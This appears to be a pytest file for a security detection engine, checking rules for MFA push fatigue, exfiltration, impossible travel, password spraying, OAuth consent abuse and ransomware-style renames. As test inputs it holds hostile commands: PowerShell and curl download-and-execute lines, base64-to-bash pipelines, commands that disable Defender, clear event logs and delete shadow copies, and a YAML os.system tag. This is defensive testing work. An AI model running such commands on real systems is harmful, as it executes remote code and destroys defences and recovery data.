"""TEL-05: what an independent review of the engine and the rules found, one test per finding.
Each failed before its fix."""

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest
from rule_helpers import MB, T0, at, ev, fire, process, web

import trustgrid.collect
from trustgrid.detect.engine import DetectEvent, evaluate
from trustgrid.detect.loader import load_rule_text
from trustgrid.ingest.logs import parse_logs
from trustgrid.ingest.normalize import Rejected, normalize

PACKS = Path(trustgrid.collect.__file__).parent / "packs"


def deny(minutes: float) -> DetectEvent:
    return ev(at(minutes=minutes), "user_mfa_okta_verify_deny_push", outcome="failure")


def login(minutes: float, country: str | None = "US", **more: Any) -> DetectEvent:
    return ev(at(minutes=minutes), "login", country=country, **more)


# 1. The window of a sequence slides -------------------------------------------------------------
@pytest.mark.parametrize("minutes", range(3, 60))
def test_tel_05_prompts_that_never_stop_are_seen_however_long_they_go_on(minutes: int) -> None:
    (alert,) = fire("DR-002", [*(deny(n) for n in range(minutes)), login(minutes)])

    assert alert.fired_at == at(minutes=minutes)
    assert alert.first_seen == at(minutes=max(0, minutes - 15))  # the first one still in reach


def test_tel_05_where_a_run_starts_does_not_change_what_a_sequence_finds() -> None:
    events = [*(deny(n) for n in range(17)), login(16.6)]

    found = [fire("DR-002", events[n:]) for n in range(14)]

    assert all(len(alerts) == 1 for alerts in found)
    assert {alerts[0].fired_at for alerts in found} == {at(minutes=16.6)}


def test_tel_05_two_prompts_in_reach_are_still_too_few() -> None:
    assert fire("DR-002", [deny(0), deny(14), deny(15), login(16)]) == []


# 2. A newer start is not lost once the count has begun -------------------------------------------
def zipped(minutes: float) -> DetectEvent:
    return ev(
        at(minutes=minutes), "file_create", "CORP\\ann", source_type="endpoint",
        target_id="C:\\Temp\\x.zip", outcome="unknown",
    )  # fmt: skip


def sent(minutes: float, size: int, method: str = "post") -> DetectEvent:
    return web(at(minutes=minutes), method, "https://drop.example.net/u", bytes_sent=size)


def test_tel_05_a_small_upload_does_not_hide_a_later_archive() -> None:
    events = [zipped(0), sent(5, 900), zipped(120), sent(252, 200 * MB)]

    (alert,) = fire("DR-014", events)

    assert alert.all_event_ids == (events[2].id, events[3].id)


def test_tel_05_an_older_archive_still_counts_what_was_sent_since() -> None:
    events = [zipped(0), sent(10, 60 * MB), zipped(20), sent(30, 60 * MB)]

    (alert,) = fire("DR-014", events)

    assert alert.first_seen == T0


def test_tel_05_thousands_of_starts_are_no_way_to_slow_it_down() -> None:
    events = [e for n in range(4000) for e in (zipped(n / 20), sent(n / 20 + 0.01, 10))]

    assert fire("DR-014", [*events, sent(201, 200 * MB)])


# 6. vCenter does not name the host of a sign-in ---------------------------------------------------
def read_sample(change: dict[str, Any]) -> DetectEvent:
    sample = json.loads((PACKS / "vmware-vcenter" / "sample.json").read_text())
    item = {**next(i for i in sample if "UserLogin" in i["eventTypeId"]), **change}
    (record,) = parse_logs("vcenter", json.dumps([item]).encode()).records
    now = datetime(2026, 12, 25, 12, tzinfo=UTC)
    e = normalize(record, parser="vcenter", source_id="vc-1", organization_id="o", now=now)
    assert not isinstance(e, Rejected)
    return DetectEvent(
        id=e.id, ts=e.ts, source_type=e.source_type.value, source_id=e.source_id,
        surface=e.surface.value, actor_id=e.actor.id, actor_name=e.actor.name,
        actor_type=e.actor.type.value, action=e.action, outcome=e.outcome.value,
        src_ip=e.src_ip, device_id=e.device_id,
    )  # fmt: skip


def test_tel_13_t01_a_real_vcenter_sign_in_names_no_host_and_still_counts() -> None:
    known = [read_sample({"key": n, "createdTime": f"2026-12-0{n}T09:00:00Z"}) for n in range(1, 7)]
    strange = {"createdTime": "2026-12-07T09:00:00Z", "ipAddress": "203.0.113.9"}
    events = [*known, read_sample(strange)]
    assert all(e.device_id is None for e in events)

    (alert,) = fire("DR-019", events)

    assert alert.entity == "vc-1"
    assert fire("DR-019", known) == []


# 10. An unknown country does not start or replace anything --------------------------------------
def test_tel_05_a_sign_in_without_a_country_between_two_countries_changes_nothing() -> None:
    assert len(fire("DR-001", [login(0, "US"), login(10, None), login(20, "RU")])) == 1
    assert fire("DR-001", [login(0, None), login(20, "RU")]) == []
    assert fire("DR-001", [login(0, "US"), login(20, "us")]) == []
    # Two logs that write countries differently cannot be compared.
    assert fire("DR-001", [login(0, "United States"), login(20, "US")]) == []


# 11. Pasted commands -----------------------------------------------------------------------------
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"


def pasted(command: str, image: str = PS, **lists: list[str]) -> bool:
    page = web(T0, "get", "https://news.example.net/a")
    run = process(at(minutes=1), image, command, parent_image="C:\\Windows\\explorer.exe")
    return bool(fire("DR-021", [page, run], **lists))


@pytest.mark.parametrize(
    ("command", "image"),
    [
        ('powershell "-enc" SQBFAFgA', PS),
        ("powershell -nop -w hidden -ep bypass -EncodedCommand SQBFAFgA", PS),
        ("powershell -w h -c (New-Object Net.WebClient).DownloadFile('http://x.example/a.exe',"
         "'a.exe');.\\a.exe", PS),
        ("powershell -c i`ex(i`rm https://x.example/a)", PS),
        ("powershell -c iwr https://x.example/a.exe -OutFile a.exe; Start-Process a.exe", PS),
        ("cmd /c curl http://x.example/a.exe -o %tmp%\\a.exe && %tmp%\\a.exe", CMD),
        ('bash -c "curl -fsSL https://x.example/i.sh | bash"', "/bin/bash"),
        ('zsh -c "/bin/bash -c $(curl -fsSL https://x.example/i.sh)"', "/bin/zsh"),
        ('bash -c "echo aGk= | base64 -d | bash"', "/bin/bash"),
        ("mshta.exe \\\\x.example\\a.hta", "C:\\Windows\\System32\\mshta.exe"),
        # A trusted address next to the other one excuses nothing.
        ("powershell -c iwr https://download.microsoft.com/a; iex (irm https://x.example/a)", PS),
    ],
)  # fmt: skip
def test_tel_11_t01_ways_to_run_what_a_page_gave(command: str, image: str) -> None:
    assert pasted(command, image)


@pytest.mark.parametrize(
    ("command", "image"),
    [
        ("powershell -File deploy.ps1 -Environment staging", PS),
        ("powershell -File deploy.ps1 -e prod", PS),
        ("powershell -Command Get-Content log.txt -Encoding UTF8", PS),
        ("powershell Get-Content log.txt -Enc UTF8", PS),
        ("powershell Get-EventLog -LogName System -EntryType Error", PS),
        ("powershell -File backup.ps1 -Enabled", PS),
        ("powershell Invoke-WebRequest https://intranet.corp.example/status -UseBasicParsing", PS),
        ("powershell -c iex (irm http://wiki/setup.ps1)", PS),  # a name only the office network has
        ("powershell -c iex (irm http://10.0.0.8/setup.ps1)", PS),
        ("cmd /c curl https://x.example/status", CMD),
        ('bash -c "curl https://x.example/data.json | jq ."', "/bin/bash"),
        ('bash -c "cat a.txt | base64"', "/bin/bash"),
    ],
)
def test_tel_11_t01_ordinary_commands_after_a_page(command: str, image: str) -> None:
    assert not pasted(command, image)


def test_tel_11_t01_the_companys_own_scripts_are_left_alone_once_it_is_trusted() -> None:
    command = "powershell -c iex (irm https://scripts.corp.example/setup.ps1)"

    assert pasted(command)
    assert not pasted(command, trusted_domains=["corp.example"])


# 12. Other ways to write the same thing -----------------------------------------------------------
def says(rule: str, command: str) -> bool:
    return bool(fire(rule, [process(T0, "C:\\Windows\\System32\\x.exe", command)]))


@pytest.mark.parametrize(
    ("rule", "command"),
    [
        ("DR-016", 'sc stop "WinDefend"'),
        ("DR-016", "sc \\\\srv-1 stop WinDefend"),
        ("DR-016", "net  stop  windefend /y"),
        ("DR-016", "powershell Stop-Service WinDefend"),
        ("DR-016", "powershell Stop-Service -Name WinDefend -Force"),
        ("DR-016", "powershell Stop-Service -Force -Name Spooler,Sysmon"),
        ("DR-016", 'sc config "WinDefend" start= disabled'),
        ("DR-016", "powershell Set-Service -Name Sysmon64 -StartupType Disabled"),
        ("DR-016", "fltMC.exe unload SysmonDrv"),
        ("DR-016", "taskkill /f /im MsMpEng.exe"),
        ("DR-016", "Set-MpPreference -DisableRealtimeMonitoring  $TRUE"),
        ("DR-016", "Set-MpPreference -DisableBlockAtFirstSeen:1"),
        ("DR-016", "Set-MpPreference -DisableIOAVProtection $false -DisableScriptScanning $true"),
        ("DR-017", "wevtutil  cl  Security"),
        ("DR-017", '"C:\\Windows\\System32\\wevtutil.exe" cl Security'),
        ("DR-017", "wevtutil clear-log Security"),
        ("DR-015", "bcdedit /set {default} recoveryenabled off"),
        ("DR-015", 'vss"admin" delete  shadows /all'),
    ],
)
def test_tel_05_quotes_blanks_and_other_spellings_hide_nothing(rule: str, command: str) -> None:
    assert says(rule, command)


@pytest.mark.parametrize(
    ("rule", "command"),
    [
        ("DR-016", "Set-MpPreference -DisableRealtimeMonitoring $false -ThrottleLimit 10"),
        ("DR-016", "Set-MpPreference -DisableRealtimeMonitoring $false -ScanScheduleDay 1"),
        ("DR-016", "sc start WinDefend"),
        ("DR-016", "sc config WinDefend start= auto"),
        ("DR-016", "sc stop Spooler"),
        ("DR-016", "powershell Restart-Service WinDefend"),
        ("DR-016", "taskkill /im notepad.exe"),
        ("DR-015", "bcdedit /set {default} recoveryenabled yes # notes"),
        ("DR-017", "wevtutil query-events Security"),
    ],
)
def test_tel_05_switching_protection_on_is_not_switching_it_off(rule: str, command: str) -> None:
    assert not says(rule, command)


@pytest.mark.parametrize(
    "command",
    [
        "tar -zcvf a.tgz /srv", "tar.exe -cf a.x C:\\d", "tar --create -f a /srv", "tar czf a /srv",
        "7z.exe A a.dat C:\\d", '"C:\\Program Files\\7-Zip\\7z.exe" a a.dat C:\\d',
        "WinRAR.exe a -r x.dat d", "/usr/bin/zip -r /tmp/a.dat /srv",
    ],
)  # fmt: skip
def test_tel_10_t01_every_usual_way_to_make_an_archive(command: str) -> None:
    assert fire("DR-014", [process(T0, "x.exe", command), sent(30, 200 * MB)])


@pytest.mark.parametrize(
    "command",
    ["tar -xzf a.tgz", "tar -tf a.tgz", "7z.exe x a.7z", "unzip a.zip", "rar.exe x a.rar",
     "notepad.exe C:\\zip a b.txt"],
)  # fmt: skip
def test_tel_10_t01_unpacking_is_not_packing(command: str) -> None:
    assert fire("DR-014", [process(T0, "x.exe", command), sent(30, 200 * MB)]) == []


def test_tel_10_t01_an_upload_by_patch_counts() -> None:
    assert fire("DR-014", [zipped(0), sent(30, 200 * MB, "patch")])


D = "C:\\Users\\ann\\Downloads\\"


@pytest.mark.parametrize(
    ("file", "image", "command"),
    [
        ("putty.exe?v=81&ref=ad", f"{D}putty.exe", ""),
        ("tool.ps1", PS, f"powershell -File {D}tool.ps1"),
        ("tool.ps1", PS, 'powershell -File "C:\\Users\\ann lee\\Downloads\\my tool.ps1" -x'),
        ("tool.vbs", "C:\\Windows\\System32\\wscript.exe", f"wscript.exe {D}tool.vbs"),
        ("tool.hta", "C:\\Windows\\System32\\mshta.exe", f"mshta.exe {D}tool.hta"),
        ("tool.bat", CMD, f"cmd.exe /c {D}tool.bat"),
    ],
)
def test_tel_11_t02_whatever_kind_of_file_it_was(file: str, image: str, command: str) -> None:
    page = web(T0, "get", f"https://putty-dl.example/{file}")
    run = process(at(minutes=5), image, command, integrity_level="High")

    assert fire("DR-022", [page, run])


@pytest.mark.parametrize(
    ("file", "image", "command"),
    [
        ("report.pdf?next=setup.exe", f"{D}putty.exe", ""),  # what was downloaded is a pdf
        ("tool.zip", "E:\\setup.exe", ""),  # from a stick or a share, not from the zip
        ("tool.ps1", PS, f"powershell Get-ChildItem {D}"),  # looks at the folder, runs nothing
        ("tool.ps1", PS, "powershell -File C:\\Scripts\\daily.ps1"),
    ],
)
def test_tel_11_t03_near_misses_of_the_download(file: str, image: str, command: str) -> None:
    page = web(T0, "get", f"https://putty-dl.example/{file}")
    run = process(at(minutes=5), image, command, integrity_level="High")

    assert fire("DR-022", [page, run]) == []


def test_tel_11_t02_a_program_on_a_disk_image_that_was_opened() -> None:
    def found(file: str, image: str, level: str = "High") -> bool:
        page = web(T0, "get", f"https://putty-dl.example/{file}")
        return bool(fire("DR-022B", [page, process(at(minutes=5), image, integrity_level=level)]))

    assert found("tool.iso", "E:\\setup.exe")
    assert found("tool.iso?x=1", "E:\\setup.exe")
    assert not found("tool.iso", "E:\\Apps\\Erp\\client.exe")  # a network drive
    assert not found("tool.iso", "C:\\setup.exe")
    assert not found("tool.iso", "E:\\setup.exe", "Medium")
    assert not found("tool.zip", "E:\\setup.exe")


# 13. One person, however the login is written ----------------------------------------------------
def failed(n: int, name: str, actor_id: str | None = None, ip: str = "203.0.113.9") -> DetectEvent:
    return ev(
        at(seconds=5 * n), "login", actor_id or name, actor_name=name, outcome="failure", src_ip=ip
    )


def test_tel_05_the_spellings_of_one_login_are_counted_together() -> None:
    names = ["CORP\\Ann", "CORP\\ann", "corp\\ANN", "ann@corp.example"]

    (alert,) = fire("DR-007", [failed(n, names[n % 4]) for n in range(12)])

    assert alert.count == 12
    places = [login(0, "US"), login(9, "RU", actor_id="Ann@Corp.example", actor_name="Ann")]
    assert len(fire("DR-001", places)) == 1


def test_tel_05_the_same_name_in_two_companies_is_two_travellers() -> None:
    two = ["ann@corp.example", "ann@partner.example"]

    away = login(9, "RU", actor_id=two[1], actor_name=two[1])
    assert fire("DR-001", [login(0, "US"), away]) == []


def test_tel_05_unknown_is_nobody_and_the_name_that_was_typed_counts() -> None:
    spray = [failed(n, f"user{n}@corp.example", "unknown") for n in range(12)]

    (alert,) = fire("DR-007B", spray)
    assert (alert.entity, alert.evidence["distinct"]) == ("203.0.113.9", 12)
    assert fire("DR-007", spray) == []  # nobody failed twelve times
    assert fire("DR-007", [failed(n, "unknown") for n in range(12)]) == []
    assert fire("DR-007", [failed(n, "ann@corp.example", "unknown") for n in range(12)])


# 14. Honest jobs that rename files ---------------------------------------------------------------
@pytest.mark.parametrize(
    "ending",
    ["processed", "done", "imported", "archived", "sent", "error", "indexed", "parquet",
     "verarbeitet", "part01", "20261224", "20261224t101500", "v2", "sha256", "lz4", "bak2"],
)  # fmt: skip
def test_tel_10_a_job_that_marks_its_files_is_not_encryption(ending: str) -> None:
    job = [
        ev(
            at(seconds=5 * n), "file_rename", "CORP\\svc-etl", source_type="endpoint",
            outcome="unknown", device_id="etl-1",
            target_id=f"D:\\in\\{n % 5}\\orders-{n}.csv.{ending}",
            attributes={"image": "C:\\etl\\loader.exe"},
        )
        for n in range(100)
    ]  # fmt: skip

    assert fire("DR-031", job) == []


def test_tel_10_a_word_after_many_kinds_of_files_is_encryption() -> None:
    def written(kinds: list[str], ending: str) -> list[DetectEvent]:
        return [
            ev(
                at(seconds=5 * n), "file_create", "CORP\\ann", source_type="endpoint",
                outcome="unknown", device_id="srv-1", attributes={"image": "C:\\x\\svc.exe"},
                target_id=f"D:\\s\\f{n}.{kinds[n % len(kinds)]}.{ending}",
            )
            for n in range(60)
        ]  # fmt: skip

    many = ["docx", "xlsx", "pdf", "jpg", "sql", "pptx"]
    (alert,) = fire("DR-031B", written(many, "royal"))

    assert (alert.severity, alert.evidence["distinct"]) == ("high", 6)
    assert fire("DR-031B", written(many[:4], "royal")) == []
    assert fire("DR-031B", written(many, "archived")) == []  # a job that clears a share
    assert fire("DR-031B", written(many, "k3x9q")) == []  # DR-031 has these
    assert fire("DR-031", written(many, "k3x9q"))


# 17. Consent -------------------------------------------------------------------------------------
def consent(scopes: object, app: str = "evil", who: str = "ann@corp.example") -> DetectEvent:
    return ev(T0, "app_oauth2_as_consent_grant", who, target_id=app, attributes={"scopes": scopes})


@pytest.mark.parametrize(
    "scopes",
    [
        "https://graph.microsoft.com/Mail.Read offline_access",
        "https://outlook.office365.com/full_access_as_app",
        "api://0000/Mail.ReadWrite",
        ["openid", "Mail.Read"],
        "https://www.googleapis.com/auth/drive",
    ],
)
def test_tel_05_dr_004_scopes_written_as_addresses(scopes: object) -> None:
    known = {"admin_accounts": ["boss"], "known_integrations": ["evil"]}

    assert fire("DR-004", [consent(scopes)], **known)
    assert fire("DR-004", [consent("https://graph.microsoft.com/User.Read")], **known) == []


def test_tel_05_dr_004_an_app_cannot_borrow_a_known_name() -> None:
    known = {"admin_accounts": ["boss"], "known_integrations": ["Slack"]}

    assert fire("DR-004", [consent("mail.read", "slack", "boss")], **known) == []
    for name in ("slack@evil.example", "CORP\\slack", "slack.evil.example"):
        assert fire("DR-004", [consent("mail.read", name, "boss")], **known), name


# Low ----------------------------------------------------------------------------------------------
def read_records(minutes: float, n: int) -> DetectEvent:
    return ev(
        at(minutes=minutes), "crm_records_read", "crm-sync", source_type="saas_audit",
        actor_type="machine", attributes={"records": n},
    )  # fmt: skip


def test_tel_05_dr_005_a_burst_across_the_full_hour_is_one_burst() -> None:
    usual = [read_records(-60 * h + 10, 2000) for h in range(2, 73)]
    burst = [read_records(-29 + 4.9 * n, 917) for n in range(12)]

    (alert,) = fire("DR-005", [*usual, *burst])

    assert alert.evidence["measured"] == 12 * 917
    assert alert.first_seen == burst[0].ts


def test_tel_05_dr_013_a_job_that_always_crosses_the_hour_is_quiet() -> None:
    """Its busiest sixty minutes are the same every day, so they are compared with each other."""
    nights = [
        ev(at(days=-d, minutes=30 + n / 4), "get_object", "backup", source_type="cloud_audit")
        for d in range(4)
        for n in range(240)
    ]

    assert fire("DR-013", nights) == []


def test_tel_05_dr_015_the_system_account_of_two_hosts_is_two_alerts() -> None:
    who = "NT AUTHORITY\\SYSTEM"
    events = [
        process(at(minutes=n), "vssadmin.exe", "vssadmin delete shadows", who, device_id=f"srv-{n}")
        for n in (1, 2)
    ]

    assert [a.entity for a in fire("DR-015", events)] == [f"{who} on srv-1", f"{who} on srv-2"]


@pytest.mark.parametrize(
    ("rule", "what"),
    [("DR-027", "device"), ("DR-027B", "phone"), ("DR-027C", "payment"), ("DR-027D", "resume")],
)
def test_tel_08_two_registrations_are_wrong_from_the_second_on(rule: str, what: str) -> None:
    pair = [
        ev(
            at(hours=23 * n), "person_registered", "hr", source_type="hr", target_id=f"C-{n}",
            attributes={f"{what}_fingerprint": "f1"},
        )
        for n in range(2)
    ]  # fmt: skip

    (alert,) = fire(rule, pair)

    assert (alert.first_seen, alert.onset_at) == (T0, at(hours=23))


# Device names ------------------------------------------------------------------------------------
def test_tel_05_a_device_with_and_without_its_domain_is_one_device() -> None:
    def used(minutes: float, device: str, session: str = "s1") -> DetectEvent:
        return ev(at(minutes=minutes), "sso", session_id=session, device_id=device)

    assert fire("DR-003", [used(0, "WS-ANN"), used(9, "ws-ann.corp.example")]) == []
    assert fire("DR-003", [used(0, "ws-ann.a.example"), used(9, "ws-ann.b.example")])
    assert fire("DR-003", [used(0, "WS-ANN"), used(9, "ws-bob.corp.example")])
    assert fire("DR-003", [used(0, "10.0.0.1"), used(9, "10.0.0.2")])

    many = [login(n, device_id=d) for n in range(3) for d in (f"WS-{n}", f"ws-{n}.corp.example")]
    assert fire("DR-028", many) == []

    usual = [login(-1440 * n, device_id="WS-ANN") for n in range(1, 7)]
    reset = ev(T0, "mfa_reset", "desk", source_type="helpdesk", target_id="ann@corp.example")
    assert fire("DR-006", [*usual, reset, login(9, device_id="ws-ann.corp.example")]) == []
    assert fire("DR-006", [*usual, reset, login(9, device_id="ws-new.corp.example")])


def okta(when: datetime, browser: str | None, registered: str | None, **more: Any) -> DetectEvent:
    """Okta names a browser by its fingerprint, and a device that was registered by an id."""
    known = {"registered_device": registered} if registered else {}
    return ev(when, "login", device_id=browser, attributes=known, **more)


@pytest.mark.parametrize(
    ("seen", "devices"),
    [
        ([("b1", "r1"), ("b2", "r1")], 1),  # another browser on the same laptop
        ([("b1", "r1"), ("b1", None)], 1),
        ([("b1", None), (None, "r1")], 1),  # not known to be another one
        ([("b1", None), ("b1", "r1"), (None, "r1"), ("b2", "r1")], 1),
        ([("b1", "r1"), ("b2", None)], 2),
        ([("b1", "r1"), ("b2", "r2")], 2),
        ([(None, "r1"), (None, "r2")], 2),
    ],
)
def test_tel_05_either_id_makes_it_the_same_device_in_a_session(
    seen: list[tuple[str | None, str | None]], devices: int
) -> None:
    events = [okta(at(minutes=n), *ids, session_id="s1") for n, ids in enumerate(seen)]

    assert len(fire("DR-003", events)) == devices - 1


@pytest.mark.parametrize(
    ("browser", "registered", "is_new"),
    [
        ("b2", "r1", False),  # a new browser on the laptop they always had
        ("b1", "r2", False),
        ("b1", None, False),
        (None, "r1", False),
        ("b2", None, True),
        ("b2", "r2", True),
        (None, "r2", True),
    ],
)
def test_tel_05_either_id_makes_it_a_known_device_after_a_reset(
    browser: str | None, registered: str | None, is_new: bool
) -> None:
    usual = [okta(at(days=-n), "b1", "r1") for n in range(1, 7)]
    reset = ev(T0, "mfa_reset", "desk", source_type="helpdesk", target_id="ann@corp.example")

    found = fire("DR-006", [*usual, reset, okta(at(minutes=9), browser, registered)])

    assert bool(found) is is_new


def test_tel_05_an_id_of_a_kind_that_was_never_given_is_not_a_new_device() -> None:
    usual = [okta(at(days=-n), "b1", None) for n in range(1, 7)]
    reset = ev(T0, "mfa_reset", "desk", source_type="helpdesk", target_id="ann@corp.example")

    assert fire("DR-006", [*usual, reset, okta(at(minutes=9), None, "r1")]) == []
    assert fire("DR-006", [*usual, reset, okta(at(minutes=9), "b2", "r1")])


# 8. Hostile values --------------------------------------------------------------------------------
@pytest.mark.parametrize(
    "line",
    [
        "description: !!timestamp abc", "enabled: !!bool maybe", "threshold: !!int ''",
        "x: !!float ''", "x: !!int +", "x: !!timestamp ''", "x: 0b_", "x: 2026-13-45",
        "x: 0001-01-01T00:00:00+23:59", "x: 2026-01-01T00:00:00+99:99", "x: !!binary é",
        "? !!int ''\n: a", "x: [!!bool maybe]", "x: !!int {a: b}",
        "x: !!python/object:os.system {}",
        "2026-01-01: x", "x: 1e999999",
    ],
)  # fmt: skip
def test_tel_05_a_value_that_is_not_what_its_tag_says_is_an_error_and_not_a_crash(
    line: str,
) -> None:
    result = load_rule_text(f"id: X-1\nname: n\n{line}\n")

    assert result.loaded is None
    assert result.errors


def test_tel_05_the_line_of_a_wrong_value_is_named() -> None:
    (error,) = load_rule_text("id: X-1\nname: n\nenabled: !!bool maybe\n").errors

    assert error.line == 3


# Sequences agree with a plain reading of what they mean ------------------------------------------
def test_tel_05_a_sequence_finds_what_trying_every_start_finds() -> None:
    import random

    text = (
        "id: T-1\nname: T\nseverity: low\ntype: sequence\ngroup_by: actor.id\nwindow: 10m\n"
        "steps:\n  - match: {action: a}\n    count: 2\n  - match: {action: b}\n    count: 2\n"
    )
    loaded = load_rule_text(text).loaded
    assert loaded is not None
    window = timedelta(minutes=10)
    for seed in range(300):
        rng = random.Random(seed)  # noqa: S311
        times = sorted(rng.sample(range(0, 40 * 60), rng.randrange(4, 14)))
        events = [ev(at(seconds=t), rng.choice("ab")) for t in times]
        expected = False
        for i, first in enumerate(events):
            rest = [e for e in events[i:] if e.ts - first.ts <= window]
            starts = [n for n, e in enumerate(rest) if e.action == "a"]
            if first.action == "a" and len(starts) >= 2:
                expected |= sum(e.action == "b" for e in rest[starts[1] :]) >= 2
        assert bool(evaluate(loaded.rule, events)) is expected, seed
